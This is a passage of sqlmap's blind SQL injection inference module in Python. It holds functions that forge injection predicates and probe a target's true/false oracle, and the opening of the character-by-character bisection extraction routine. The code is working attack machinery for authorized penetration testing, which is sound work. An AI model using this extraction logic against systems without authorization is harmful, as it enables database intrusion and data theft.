#!/usr/bin/env python

"""
Copyright (c) 2006-2027 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

from __future__ import division

import heapq
import re
import time

from lib.core.agent import agent
from lib.core.common import Backend
from lib.core.common import calculateDeltaSeconds
from lib.core.common import dataToStdout
from lib.core.common import decodeDbmsHexValue
from lib.core.common import decodeIntToUnicode
from lib.core.common import filterControlChars
from lib.core.common import getCharset
from lib.core.common import getCounter
from lib.core.common import getFileItems
from lib.core.common import getPartRun
from lib.core.common import getTechnique
from lib.core.common import getTechniqueData
from lib.core.common import getText
from lib.core.common import predictValue
from lib.core.common import removeDynamicContent
from lib.core.common import hashDBRetrieve
from lib.core.common import hashDBWrite
from lib.core.common import incrementCounter
from lib.core.common import isDigit
from lib.core.common import isListLike
from lib.core.common import joinSurrogates
from lib.core.common import randomInt
from lib.core.common import safeStringFormat
from lib.core.common import singleTimeWarnMessage
from lib.core.common import zeroDepthSearch
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.data import paths
from lib.core.data import queries
from lib.core.enums import ADJUST_TIME_DELAY
from lib.core.enums import CHARSET_TYPE
from lib.core.enums import DBMS
from lib.core.enums import PAYLOAD
from lib.core.exception import SqlmapThreadException
from lib.core.exception import SqlmapUnsupportedFeatureException
from lib.core.wordlist import Wordlist
from lib.core.settings import BOOLEAN_MODEL_MATCH_RATIO
from lib.core.settings import CHAR_INFERENCE_MARK
from lib.core.settings import HUFFMAN_PROBE_LIMIT
from lib.core.settings import HUFFMAN_PRIOR_WEIGHTS
from lib.core.settings import CATALOG_IDENTIFIERS_PRIOR_PEAK
from lib.core.settings import DUMP_CHARSET_STABLE_ROWS
from lib.core.settings import DUMP_CONTEXT_MIX_ALPHA
from lib.core.settings import DUMP_CONTEXT_ORDER
from lib.core.settings import DUMP_LZ_HISTORY
from lib.core.settings import DUMP_LZ_MAX_MISSES
from lib.core.settings import DUMP_LZ_MAX_VALUE
from lib.core.settings import DUMP_LZ_MIN_MATCH
from lib.core.settings import DUMP_MATCH_HISTORY_LIMIT
from lib.core.settings import DUMP_MATCH_ORDER
from lib.core.settings import LOW_CARDINALITY_MAX_GUESSES
from lib.core.settings import LOW_CARDINALITY_THRESHOLD
from lib.core.settings import NAME_PREDICTION_CONTEXTS
from lib.core.settings import NAME_MARKOV_ORDER
from lib.core.settings import ORACLE_LITMUS_CHECK_EVERY
from lib.core.settings import ORACLE_TRUE_STREAK
from lib.core.settings import PREDICTION_FEEDBACK_MAX_ITEMS
from lib.core.settings import PREDICTION_FEEDBACK_MAX_LENGTH
from lib.core.settings import INFERENCE_BLANK_BREAK
from lib.core.settings import INFERENCE_EQUALS_CHAR
from lib.core.settings import INFERENCE_GREATER_CHAR
from lib.core.settings import INFERENCE_MARKER
from lib.core.settings import INFERENCE_NOT_EQUALS_CHAR
from lib.core.settings import INFERENCE_UNKNOWN_CHAR
from lib.core.settings import MAX_BISECTION_LENGTH
from lib.core.settings import MAX_INT
from lib.core.settings import MAX_REVALIDATION_STEPS
from lib.core.settings import NULL
from lib.core.settings import PARTIAL_HEX_VALUE_MARKER
from lib.core.settings import PARTIAL_VALUE_MARKER
from lib.core.settings import PAYLOAD_DELIMITER
from lib.core.settings import RANDOM_INTEGER_MARKER
from lib.core.settings import UNREACHABLE_POSITION
from lib.core.settings import VALID_TIME_CHARS_RUN_THRESHOLD
from lib.core.threads import _SequenceMatcher
from lib.core.threads import getCurrentThreadData
from lib.core.threads import runThreads
from lib.core.unescaper import unescaper
from lib.request.connect import Connect as Request
from lib.techniques.blind import multibit
from lib.utils.progress import ProgressBar
from lib.utils.safe2bin import safecharencode
from lib.utils.xrange import xrange
from thirdparty import six

# Sentinel returned by the (default-on, '--no-huffman') Huffman retrieval meaning "this character
# is outside the ASCII model (e.g. multi-byte/Unicode) - defer to the classic bisection".
_HUFFMAN_FALLBACK = object()

class _LowCardHit(Exception):
    pass

class _FailingQuery(Exception):
    pass

# Cache of character-level Markov priors keyed by (order, scale, dbms); built once per process
_huffmanPriorCache = {}

def normalizedExpression(expression):
    """
    Row-independent form of a per-row retrieval expression: the paginated offset/limit that varies
    from row to row is masked so every row of the same column maps to a single key. Used to group a
    column's values for low-cardinality guessing and for its per-column online Huffman model.

    >>> normalizedExpression("SELECT name FROM users LIMIT 3,1") == normalizedExpression("SELECT name FROM users LIMIT 7,1")
    True
    >>> normalizedExpression("SELECT name FROM (SELECT name, ROW_NUMBER() OVER (ORDER BY id) AS CAP FROM users)x WHERE CAP=3") == normalizedExpression("SELECT name FROM (SELECT name, ROW_NUMBER() OVER (ORDER BY id) AS CAP FROM users)x WHERE CAP=7")
    True
    >>> normalizedExpression("SELECT FIRST 1 SKIP 3 name FROM users") == normalizedExpression("SELECT FIRST 1 SKIP 7 name FROM users")
    True
    """

    retVal = expression

    for pattern in (r"\bLIMIT\s+\d+\s*,\s*\d+", r"\bLIMIT\s+\d+\s+OFFSET\s+\d+", r"\bOFFSET\s+\d+", r"\bLIMIT\s+\d+", r"\bROWNUM\b\s*[<>=]+\s*\d+", r"\bTOP\s+\d+", r"\bFETCH\s+(?:FIRST|NEXT)\s+\d+",
                    r"\bCAP\s*[<>=]+\s*\d+", r"\bROWS\s+\d+\s+TO\s+\d+", r"\bSKIP\s+\d+", r"%VID\s*>\s*\d+", r"\bTOP\s*\(\s*\d+\s*,\s*\d+\s*\)", r"\bx\.y-1=\d+"):
        retVal = re.sub(pattern, lambda match: re.sub(r"\d+", "?", match.group(0)), retVal, flags=re.I)

    return retVal

def replaceInferenceOperator(payload, replacement):
    """
    Replaces only the inference comparison operator (i.e. the one right in front of the compared
    value placeholder), leaving any other occurrence (e.g. inside the original parameter value) intact

    >>> replaceInferenceOperator("1FF>6182 AND ASCII(SUBSTRING((%s),%d,1))>%d", "!=")
    '1FF>6182 AND ASCII(SUBSTRING((%s),%d,1))!=%d'
    >>> replaceInferenceOperator("a>b AND SUBSTR((%s),%d,1)>'%c'", "=")
    "a>b AND SUBSTR((%s),%d,1)='%c'"
    """

    return re.sub(r"%s(?=%%d|'%%c')" % re.escape(INFERENCE_GREATER_CHAR), lambda match: replacement, payload)

def _charInferenceOperand(payload):
    """
    Locates the compared operand around the '%c' character-inference marker, returning
    (start, end, operand) so a set-membership predicate can be built in its place, or None.

    >>> _charInferenceOperand("1 AND SUBSTR((%s),%d,1)>'%c'--")[2]
    'SUBSTR((%s),%d,1)'
    >>> _charInferenceOperand("1 AND '%c'<SUBSTRING((%s),%d,1)--")[2]
    'SUBSTRING((%s),%d,1)'
    >>> _charInferenceOperand("1 AND ORD(MID((%s),%d,1))>%d--") is None
    True
    """

    marker = "'%s'" % CHAR_INFERENCE_MARK
    position = payload.find(marker)

    while position != -1:
        # standard form: <operand> > '<marker>'
        cursor = position - 1
        while cursor >= 0 and payload[cursor].isspace():
            cursor -= 1

        if cursor >= 0 and payload[cursor] == INFERENCE_GREATER_CHAR:
            cursor -= 1
            while cursor >= 0 and payload[cursor].isspace():
                cursor -= 1

            if cursor >= 0 and payload[cursor] == ")":
                depth, index = 0, cursor
                while index >= 0:
                    if payload[index] == ")":
                        depth += 1
                    elif payload[index] == "(":
                        depth -= 1
                        if depth == 0:
                            break
                    index -= 1

                if depth == 0 and index >= 0:
                    start = index - 1
                    while start >= 0 and (payload[start].isalnum() or payload[start] in "_.$"):
                        start -= 1
                    start += 1
                    operand = payload[start:cursor + 1]

                    if "%s" in operand and "%d" in operand:
                        return start, position + len(marker), operand

        # reversed form (e.g. Mckoi): '<marker>' < <operand>
        cursor = position + len(marker)
        while cursor < len(payload) and payload[cursor].isspace():
            cursor += 1

        if cursor < len(payload) and payload[cursor] == "<":
            cursor += 1
            while cursor < len(payload) and payload[cursor].isspace():
                cursor += 1

            start = cursor
            while cursor < len(payload) and (payload[cursor].isalnum() or payload[cursor] in "_.$"):
                cursor += 1
            while cursor < len(payload) and payload[cursor].isspace():
                cursor += 1

            if cursor < len(payload) and payload[cursor] == "(":
                depth, index = 0, cursor
                while index < len(payload):
                    if payload[index] == "(":
                        depth += 1
                    elif payload[index] == ")":
                        depth -= 1
                        if depth == 0:
                            break
                    index += 1

                if depth == 0 and index < len(payload):
                    operand = payload[start:index + 1]
                    if "%s" in operand and "%d" in operand:
                        return position, index + 1, operand

        position = payload.find(marker, position + len(marker))

    return None

def _charLengthExpression():
    """
    Returns the DBMS's length query wrapped around an expression placeholder (e.g. LENGTH((%s))),
    used to detect the end of a string on character-comparison templates where an empty literal cannot
    be told apart from a space (e.g. Derby pads shorter strings in comparisons: '' = ' ' is TRUE).
    """

    root = queries[Backend.getIdentifiedDbms()]
    query = root.charlength.query if "charlength" in root else root.length.query

    return query.replace("%s", "(%s)")

def _charMembershipPayload(payload, operandInfo, ordinals, expressionUnescaped, idx):
    """
    Forges a '%c'-style inference payload asking whether the character at idx is in `ordinals`.
    Ordinal 0 stands for the end-of-string (and NULL) marker, as in the ordinal (ORD(...)) templates;
    it is expressed through the expression length instead of an empty string literal because some
    DBMSes treat '' and ' ' as equal in comparisons (so the latter could never be read otherwise).
    """

    start, end, operand = operandInfo
    literals = [unescaper.escape("'%s'" % decodeIntToUnicode(_)) for _ in sorted(ordinals) if _]
    parts, params = [], []
    lengthExpr = _charLengthExpression()

    if literals:
        # guard the literal membership with the length check: on trailing-space-insensitive
        # comparisons (e.g. Derby, where '' = ' ' is TRUE) a past-the-end empty string would
        # otherwise match a space member
        parts.append("(" + lengthExpr + " >= %d AND " + operand + " IN (%s))")
        params.extend((expressionUnescaped, idx, expressionUnescaped, idx, ",".join(literals)))

    if 0 in ordinals:
        parts.append("(" + lengthExpr + " < %d)")
        params.extend((expressionUnescaped, idx))
        parts.append("(" + operand + " IS NULL)")
        params.extend((expressionUnescaped, idx))

    predicate = "(" + " OR ".join(parts) + ")"
    template = payload.replace(payload[start:end], predicate)  # Note: (time-based) vector can contain more of them (e.g. SAP MaxDB)

    return safeStringFormat(template, tuple(params))

def _charEndPayload(payload, operandInfo, expressionUnescaped, idx):
    """
    Forges a '%c'-style inference payload asking whether there is a character at idx (i.e. expression
    length is at least idx), used as the end-of-string probe in place of the ordinal '>0' comparison.
    """

    start, end, _ = operandInfo
    predicate = "(" + _charLengthExpression() + " >= %d)"
    template = payload.replace(payload[start:end], predicate)  # Note: (time-based) vector can contain more of them (e.g. SAP MaxDB)

    return safeStringFormat(template, (expressionUnescaped, idx))

def getHuffmanPrior(order, scale, dbms=None):
    """
    Character-level order-N Markov model {context: {ordinal: count}} used to warm the Huffman
    set-membership tree during blind NAME enumeration (so it predicts from the first character rather
    than cold). Trained on the app-identifier wordlists (common-tables/common-columns) plus, when the
    back-end is fingerprinted, the system/catalog identifiers harvested for that DBMS (from the matching
    [<DBMS>] section of catalog-identifiers.tx_ - a single global model dilutes across dialects).
    Per-context counts are scaled to a peak of `scale`. Retrieval is correct regardless of this model.
    """

    if (order, scale, dbms) in _huffmanPriorCache:
        return _huffmanPriorCache[(order, scale, dbms)]

    prior = {}
    names = []

    for path in (paths.COMMON_COLUMNS, paths.COMMON_TABLES):
        try:
            names.extend(getFileItems(path))
        except Exception:
            pass

    if dbms:
        wordlist = None
        try:
            wordlist = Wordlist(paths.CATALOG_IDENTIFIERS)  # transparently decompresses the shipped .tx_
            section = None
            for line in wordlist:
                line = getText(line).strip()
                if not line or line.startswith('#'):
                    continue
                if line.startswith('[') and line.endswith(']'):
                    section = line[1:-1]
                elif section == dbms:
                    names.append(line)
        except Exception:
            pass
        finally:
            if wordlist is not None:
                wordlist.closeFP()

    for name in names:
        terminated = name + "\x00"
        for i in xrange(len(terminated)):
            ordinal = ord(terminated[i])
            if ordinal < 128:
                counts = prior.setdefault(terminated[max(0, i - order):i], {})
                counts[ordinal] = counts.get(ordinal, 0) + 1

    for counts in prior.values():
        peak = max(counts.values()) or 1
        for ordinal in counts:
            counts[ordinal] = max(1, int(round(counts[ordinal] * float(scale) / peak)))

    _huffmanPriorCache[(order, scale, dbms)] = prior
    return prior

def contextWeights(model, prior, order, prefix):
    """
    Combined next-character weights P(next | last `order` chars) from the per-run online `model` plus
    the optional shipped Markov `prior`, backing off to shorter contexts (Katz-style) when the deepest
    context has not been seen yet. The online model is snapshotted under kb.locks.prediction because
    value-parallel workers may mutate it concurrently (a bare iteration could otherwise raise).
    """

    weights = {}
    context = prefix[-order:] if order > 0 else ""

    while True:
        with kb.locks.prediction:
            online = dict(model.get(context) or ())
        for source in (online, prior.get(context) if prior is not None else None):
            if source:
                for symbol, count in source.items():
                    weights[symbol] = weights.get(symbol, 0) + count

        if weights or not context:
            break

        context = context[1:]

    return weights

def _printableAscii(value):
    return all(32 <= ord(_) < 127 for _ in value)

def _lzPrefixCandidate(values, length=None):
    """
    Returns the longest repeated printable-ASCII prefix among recent column values (weighted by how
    many rows share it), or None. A prefix is only eligible when it occurs at least twice and is
    shorter than the known cell length.
    """

    counts = {}
    for value in values:
        value = value or ""
        if not _printableAscii(value):
            continue
        limit = min(len(value) - 1, DUMP_LZ_MAX_VALUE)
        if length is not None:
            limit = min(limit, length - 1)
        for size in xrange(DUMP_LZ_MIN_MATCH, limit + 1):
            prefix = value[:size]
            counts[prefix] = counts.get(prefix, 0) + 1

    candidates = [(len(prefix) * (count - 1), len(prefix), prefix) for prefix, count in counts.items() if count >= 2]
    return max(candidates)[2] if candidates else None

def _lzMatchCondition(expressionUnescaped, start, span, literal):
    """
    Builds a byte/case-exact SQL predicate saying substring(expr, start, span) == literal, using the
    DBMS's own <substring> and <hex> query atoms on both sides (so collation/case/representation
    differences cancel). Returns None when the payload cannot be built safely.
    """

    if not literal or span <= 0 or start <= 0 or not _printableAscii(literal):
        return None

    dbms = Backend.getIdentifiedDbms()
    if not dbms or dbms not in queries:
        return None
    root = queries[dbms]

    if "substring" not in root or "hex" not in root:
        return None

    try:
        substringQuery = getattr(root.substring, "query", None)
        hexQuery = getattr(root.hex, "query", None)
        if not substringQuery or not hexQuery or hexQuery.count("%s") != 1:
            return None

        quoted = unescaper.escape("'%s'" % literal.replace("'", "''"))
        if Backend.isDbms(DBMS.MSSQL):  # Note: same type (NVARCHAR) as of the (casted) expression because of the different binary form
            quoted = root.cast.query % quoted
        substringExpr = substringQuery % (expressionUnescaped, start, span)
        return "(%s)=(%s)" % (hexQuery % substringExpr, hexQuery % quoted)
    except Exception:
        return None

def _probeLzCondition(condition, timeBasedCompare):
    """
    Probes a raw SQL boolean condition through the active injection vector. Returns True only on a
    positive oracle answer; any failure/unsupported context returns False (optimization only).
    """

    if not condition:
        return False

    try:
        techniqueData = getTechniqueData()
        if techniqueData is None or not techniqueData.get("vector") or INFERENCE_MARKER not in techniqueData.get("vector"):
            return False
        forgedQuery = agent.suffixQuery(agent.prefixQuery(techniqueData.vector.replace(INFERENCE_MARKER, condition)))
        result = Request.queryPage(agent.payload(newValue=forgedQuery), timeBasedCompare=timeBasedCompare, raise404=False)
        incrementCounter(getTechnique())
        return bool(result)
    except Exception:
        return False

def contextMixLeaves(model, order, prefix):
    """
    Hierarchical Dirichlet PPM-style context mixing for per-column dump Huffman trees.

    Starts from the order-0 posterior (online unigram counts + HUFFMAN_PRIOR_WEIGHTS as pseudo-counts)
    and successively conditions on suffix contexts of length 1..order present in `model`:
    P_k(s) = (c_k(s) + alpha * P_{k-1}(s)) / (N_k + alpha). Returns a 128-element weight vector
    directly (all positive by construction, so every byte remains reachable in the Huffman tree).
    The model is snapshotted under kb.locks.prediction for thread safety.
    """

    snapshots = {}

    with kb.locks.prediction:
        for span in xrange(0, min(order, len(prefix)) + 1):
            key = prefix[-span:] if span else ""
            snapshots[span] = dict(model.get(key) or ())

    counts = snapshots.get(0) or {}
    leaves = [counts.get(symbol, 0) + HUFFMAN_PRIOR_WEIGHTS.get(symbol, 1) for symbol in xrange(128)]

    for span in xrange(1, min(order, len(prefix)) + 1):
        counts = snapshots.get(span) or {}
        if not counts:
            continue

        mass = sum(leaves) or 1.0
        leaves = [counts.get(symbol, 0) + DUMP_CONTEXT_MIX_ALPHA * leaves[symbol] / mass for symbol in xrange(128)]

    return leaves

def valueMatchCondition(expressionUnescaped, value):
    """
    Boolean SQL that is TRUE iff (expressionUnescaped) equals the whole `value` (extracted so far as a
    string), or None when a whole-value equality cannot be trusted and the caller must fall back to
    per-character extraction. Used by low-cardinality guessing and by the value-parallel self-verification.

    Returns None for values containing non-ASCII characters: those are extracted correctly byte-wise by
    the classic bisection, but a single quoted/CHAR()-encoded literal may not round-trip to the same
    bytes on every back-end, so a whole-value "=" could spuriously miss (and, for verification, drive a
    needless re-extraction). ASCII values compare reliably.

    On SQLite (dynamically typed) the dump's COALESCE(col, ...) wrapper loses column affinity, so for a
    numeric column "1 = '1'" is FALSE and the quoted form would never hit; there we ALSO test the bare-
    number form. That extra form is emitted ONLY for SQLite: on strictly-typed engines (e.g. PostgreSQL)
    "text = 1" is a hard type error that would abort the whole boolean, and there the expression is already
    text-cast so the quoted form matches anyway. Correctness is unaffected either way - this only decides
    whether a whole-value shortcut hits or falls back to per-character extraction.

    MySQL and Microsoft SQL Server compare strings case-insensitively by default (the latter also ignores
    trailing spaces, i.e. '' = ' '), so there the comparison is forced to be a binary one. Some others ignore
    only the trailing spaces, so there both sides are being terminated with a non-space character.

    >>> valueMatchCondition("q", "abc").count("OR")
    0
    >>> valueMatchCondition("q", u"caf\\xe9") is None
    True
    """

    if value is None or any(ord(_) >= 128 for _ in value):
        return None

    quoted = unescaper.escape("'%s'" % value) if "'" not in value else unescaper.escape("%s" % value, quote=False)
    if "'" in value and "'" in quoted:  # Note: not escaped (e.g. there is no CHR() on SAP HANA)
        quoted = "'%s'" % value.replace("'", "''")

    dbms = Backend.getIdentifiedDbms()

    if dbms == DBMS.MYSQL:
        condition = "(%s)%sBINARY %s" % (expressionUnescaped, INFERENCE_EQUALS_CHAR, quoted)
    elif dbms == DBMS.MSSQL and not Backend.isVersionWithin(("2000",)):  # Note: no (MAX) there
        cast = "CAST(%s AS VARBINARY(MAX))" % queries[dbms].cast.query
        condition = "%s%s%s" % (cast % ("(%s)" % expressionUnescaped), INFERENCE_EQUALS_CHAR, cast % ("(%s)" % quoted))
    elif dbms == DBMS.ACCESS:   # Note: otherwise case-insensitive, while result of a subquery is being trimmed to 255 characters
        if len(value) >= 255:
            return None
        condition = "STRCOMP((%s),%s,0)=0" % (expressionUnescaped, quoted)
    elif dbms in (DBMS.DB2, DBMS.FIREBIRD, DBMS.INFORMIX, DBMS.SYBASE):  # Note: otherwise trailing spaces are being ignored (e.g. 'foo ' = 'foo')
        mark = unescaper.escape("'x'")
        condition = "%s%s%s" % (queries[dbms].concatenate.query % ("(%s)" % expressionUnescaped, mark), INFERENCE_EQUALS_CHAR, queries[dbms].concatenate.query % (quoted, mark))
    else:
        condition = "(%s)%s%s" % (expressionUnescaped, INFERENCE_EQUALS_CHAR, quoted)

    if re.match(r"\A-?\d+(\.\d+)?\Z", value) and dbms == DBMS.SQLITE:
        condition = "(%s OR (%s)%s%s)" % (condition, expressionUnescaped, INFERENCE_EQUALS_CHAR, value)

    return condition

def oracleReliabilityLitmus(expressionUnescaped, value, timeBasedCompare):
    """
    Known-answer differential health-check on the inference oracle, using the value just extracted.
    Fires TWO probes on the SAME cell: "(expr) = value" (must be TRUE) and "(expr) = <value with one
    character corrupted>" (must be FALSE). A healthy oracle answers TRUE/FALSE; an always-true channel
    (e.g. a WAF returning 200 for everything, a reads-everything-true endpoint) trips the FALSE probe,
    and a flaky/degraded one trips either - so silent data corruption becomes a detectable signal.

    Returns True if the oracle behaved consistently (or the check is not applicable), False on a detected
    inconsistency. Skips (returns True) for values valueMatchCondition() cannot reliably compare (non-ASCII).
    """

    if not value or valueMatchCondition(expressionUnescaped, value) is None:
        return True

    # a definitely-different copy: flip the last character to a neighbour that cannot equal it
    corrupt = value[:-1] + ("a" if value[-1] != "a" else "b")
    corruptCondition = valueMatchCondition(expressionUnescaped, corrupt)
    if corruptCondition is None:
        return True

    try:
        truthy = agent.suffixQuery(agent.prefixQuery(getTechniqueData().vector.replace(INFERENCE_MARKER, valueMatchCondition(expressionUnescaped, value))))
        mustBeTrue = Request.queryPage(agent.payload(newValue=truthy), timeBasedCompare=timeBasedCompare, raise404=False)
        incrementCounter(getTechnique())

        falsy = agent.suffixQuery(agent.prefixQuery(getTechniqueData().vector.replace(INFERENCE_MARKER, corruptCondition)))
        mustBeFalse = Request.queryPage(agent.payload(newValue=falsy), timeBasedCompare=timeBasedCompare, raise404=False)
        incrementCounter(getTechnique())
    except Exception:
        return True   # a transient hiccup is not evidence of an unreliable oracle

    return bool(mustBeTrue) and not bool(mustBeFalse)

def _checkOracle(timeBasedCompare, value=None, initial=False):
    """
    Makes sure that the target still distinguishes TRUE from FALSE, as otherwise (e.g. expired session) everything is being
    read as FALSE (i.e. as an end of the value) or as TRUE (i.e. as an endless junk). Only the opposite of the last answer
    has to be checked. Returns False if the retrieved value should be discarded
    """

    technique = getTechnique()
    vector = getattr(getTechniqueData(), "vector", None)

    if kb.bruteMode or not vector or kb.knownAnswers.get(technique) is False or initial and technique in kb.knownAnswers:
        return True

    def check(expected=True):
        number = randomInt()
        query = agent.suffixQuery(agent.prefixQuery(vector.replace(INFERENCE_MARKER, "%d=%d" % (number, number if expected else number + 1))))
        incrementCounter(technique)
        return bool(Request.queryPage(agent.payload(newValue=query), timeBasedCompare=timeBasedCompare, raise404=False)) is expected

    if technique not in kb.knownAnswers and (initial or value):
        if check() and (initial or check(False)):
            truePage = getCurrentThreadData().lastPage
            if initial and not check(False):    # e.g. already expired session (i.e. all pages are the same as the original one)
                Request.checkTarget(lambda: check() and check(False))
            elif initial and not timeBasedCompare and not any((kb.trueTemplate, kb.falseTemplate)):     # e.g. resumed session
                kb.trueTemplate, kb.falseTemplate = truePage, getCurrentThreadData().lastPage
            kb.knownAnswers[technique] = True
        elif value:
            kb.knownAnswers[technique] = False      # Note: check itself is not usable for the target (e.g. WAF)
        return True

    pending = [not kb.trueAnswers]

    return Request.checkTarget(lambda: check(pending.pop()) if pending else check() and check(False))

def _resemblesNeitherModel(page):
    """
    Returns True when a boolean extraction response resembles NEITHER the calibrated TRUE nor FALSE
    model (kb.trueTemplate / kb.falseTemplate - for a resumed session set by _checkOracle()). A transient response that keeps the expected HTTP code
    but swaps the body for junk (WAF/CDN interstitial, captcha, maintenance banner, empty/truncated
    page) is invisible to the HTTP-code check, so it is flagged here for an extra validateChar re-check.

    This only ever ADDS a re-validation - it never changes a decided bit - so it is a safe no-op on a
    clean target (every response resembles its own model) and when no models were recorded (a non-boolean
    technique).
    """

    refs = [_ for _ in (kb.trueTemplate, kb.falseTemplate) if _]
    if not refs:
        return False
    if page is None:
        return True
    if page in refs:
        return False

    cleaned = removeDynamicContent(page)
    for ref in refs:
        if _SequenceMatcher(None, removeDynamicContent(ref), cleaned).quick_ratio() >= BOOLEAN_MODEL_MATCH_RATIO:
            return False

    return True

def recordDumpValue(columnKey, value):
    """
    Records a retrieved dump cell into the column's models: low-cardinality cache (frequency-tracked so
    the most common values are probed first; bounded so a clearly high-cardinality column stops
    accumulating), observed character set, length histogram and the match model's history. Guarded by
    the prediction lock because value-parallel dump workers update these concurrently.
    """

    ordinals = set(ord(_) for _ in value if ord(_) < 128)

    with kb.locks.prediction:
        seen = kb.lowCardCache.setdefault(columnKey, {})
        if value in seen or len(seen) <= LOW_CARDINALITY_THRESHOLD + 2:
            seen[value] = seen.get(value, 0) + 1

        if ordinals:
            existing = kb.dumpCharset.setdefault(columnKey, set())
            grew = not ordinals.issubset(existing)   # did this row introduce a never-seen character?
            existing.update(ordinals)
            # Trust the observed alphabet as closed only after it stays unchanged for several consecutive
            # rows. A column that keeps growing (monotonic PK, high-entropy text) resets the counter and
            # never triggers the restricted search, so it is never charged the miss-then-escalate cost.
            kb.dumpCharsetStable[columnKey] = 0 if grew else kb.dumpCharsetStable.get(columnKey, 0) + 1

        lengths = kb.dumpLengths.setdefault(columnKey, {})
        lengths[len(value)] = lengths.get(len(value), 0) + 1

        if value and len(value) <= DUMP_LZ_MAX_VALUE and _printableAscii(value):
            lzValues = kb.dumpMatch.setdefault("values", {}).setdefault(columnKey, [])
            if value in lzValues:
                lzValues.remove(value)
            lzValues.append(value)
            if len(lzValues) > DUMP_LZ_HISTORY:
                del lzValues[:-DUMP_LZ_HISTORY]

        history, table = kb.dumpMatch["history"], kb.dumpMatch["table"]
        if len(history) > DUMP_MATCH_HISTORY_LIMIT:  # Note: plain reset (a sliding window would keep more on huge dumps)
            del history[:]
            table.clear()
        for char in value + "\0":
            if len(history) >= DUMP_MATCH_ORDER:
                table["".join(history[-DUMP_MATCH_ORDER:])] = len(history)
            history.append(char)

def bisection(payload, expression, length=None, charsetType=None, firstChar=None, lastChar=None, dump=False, resume=True):
    """
    Bisection algorithm that can be used to perform blind SQL injection
    on an affected host
    """

    abortedFlag = False
    trusted = True
    recovered = []
    showEta = False
    partialValue = u""
    finalValue = None
    retrievedLength = 0
    columnKey = None
    hexEncoded = False

    if payload is None:
        return 0, None

    arguments = (payload, expression, length, charsetType, firstChar, lastChar, dump)

    if charsetType is None and conf.charset:
        # conf.charset is fixed for the whole run; compute the table once, not per bisection() call
        if kb.cache.charsetAsciiTbl is None:
            kb.cache.charsetAsciiTbl = sorted(set(ord(_) for _ in conf.charset + ' '))  # Note: space being used in place of NULL
        asciiTbl = kb.cache.charsetAsciiTbl
    else:
        if charsetType is not None and conf.hexConvert and Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.MAXDB):
            charsetType = CHARSET_TYPE.HEXADECIMAL  # Note: hexadecimal form has a prefix '0x'

        asciiTbl = getCharset(charsetType)

    threadData = getCurrentThreadData()
    threadData.lowCardHit = False  # set when this value is confirmed by the (self-verifying) low-card guess
    timeBasedCompare = (getTechnique() in (PAYLOAD.TECHNIQUE.TIME, PAYLOAD.TECHNIQUE.STACKED))
    confFirstChar, confLastChar = (conf.firstChar, conf.lastChar) if dump or not any((conf.dumpTable, conf.dumpAll, conf.search)) else (None, None)  # Note: truncated names (e.g. of columns) are useless for the dump itself
    rangeLimited = bool(confFirstChar or confLastChar or firstChar or lastChar)
    retVal = hashDBRetrieve(expression, checkConf=True) if resume and not rangeLimited else None  # Note: stored (complete) value doesn't correspond to a --first/--last range

    if retVal:
        if conf.repair and INFERENCE_UNKNOWN_CHAR in retVal:
            pass
        elif PARTIAL_HEX_VALUE_MARKER in retVal:
            retVal = retVal.replace(PARTIAL_HEX_VALUE_MARKER, "")

            if retVal and conf.hexConvert:
                partialValue = retVal
                infoMsg = "resuming partial value: %s" % safecharencode(partialValue)
                logger.info(infoMsg)
        elif PARTIAL_VALUE_MARKER in retVal:
            retVal = retVal.replace(PARTIAL_VALUE_MARKER, "")

            if retVal and not conf.hexConvert:
                partialValue = retVal
                infoMsg = "resuming partial value: %s" % safecharencode(partialValue)
                logger.info(infoMsg)
        else:
            infoMsg = "resumed: %s" % safecharencode(retVal)
            logger.info(infoMsg)

            return 0, safecharencode(retVal) if kb.safeCharEncode else retVal

    hashDBKey = expression      # Note: expression can be changed (i.e. reduced) from here on

    if Backend.isDbms(DBMS.MCKOI):
        match = re.search(r"\ASELECT\b(.+)\bFROM\b(.+)\Z", expression, re.I)
        if match:
            original = queries[Backend.getIdentifiedDbms()].inference.query
            right = original.split('<')[1]
            payload = payload.replace(right, "(SELECT %s FROM %s)" % (right, match.group(2).strip()))
            expression = match.group(1).strip()

    elif Backend.isDbms(DBMS.FRONTBASE):
        match = re.search(r"\ASELECT\b(\s+TOP\s*\([^)]+\)\s+)?(.+)\bFROM\b(.+)\Z", expression, re.I)
        if match:
            payload = replaceInferenceOperator(payload, " FROM %s)%s" % (match.group(3).strip(), INFERENCE_GREATER_CHAR))
            payload = payload.replace("SUBSTRING", "(SELECT%sSUBSTRING" % (match.group(1) if match.group(1) else " "), 1)
            expression = match.group(2).strip()

    elif Backend.isDbms(DBMS.ACCESS):
        # Note: result of a subquery is being trimmed to 255 characters, hence, characters have to be taken from the inside of it
        match = re.search(r"(?i)\ASELECT\s+(TOP\s+\d+\s+)?", expression)
        if match:
            index = (zeroDepthSearch(expression, " FROM ") or [None])[0]
            if index:
                payload = replaceInferenceOperator(payload, "%s)%s" % (unescaper.escape(expression[index:]), INFERENCE_GREATER_CHAR))
                payload = payload.replace("(65536+ASCW(", "(SELECT %s(65536+ASCW(" % (match.group(1) or ""), 1)
            expression = expression[match.end():index]

    try:
        # kb.partRun tags the enumeration context so predictive inference (predictValue) fires for BOTH
        # the value-parallel and the classic serial name-enumeration paths. It is derived from the call
        # stack here (alias form for prediction; raw for API/JSON tagging); the derivation only overwrites
        # when it finds a match, so it does NOT clobber the context the value-parallel helper set for its
        # worker threads (whose call stack does not include the enumeration method -> getPartRun is None).
        derivedPartRun = getPartRun(alias=not (conf.api or conf.reportJson))
        if derivedPartRun is not None:
            kb.partRun = derivedPartRun

        _checkOracle(timeBasedCompare, initial=True)

        # Note: in case of (--file-read) file content and switch '--hex' hexadecimal digits are being retrieved
        digits, prefix = 1, ""
        if kb.fileReadMode:
            digits = 2
        elif conf.hexConvert:
            digits = 4 if Backend.getIdentifiedDbms() in (DBMS.MSSQL, DBMS.HSQLDB, DBMS.H2) else 2     # UTF-16 (cf. decodeDbmsHexValue())
            prefix = "0x" if Backend.isDbms(DBMS.MSSQL) else "2E" if Backend.isDbms(DBMS.MAXDB) else ""     # Note: leading dot in case of SAP MaxDB (cf. nullAndCastField())

        if partialValue:
            firstChar = len(partialValue)
        elif re.search(r"(?i)(\b|CHAR_)(LENGTH|LEN|COUNT)\(", expression):
            firstChar = 0
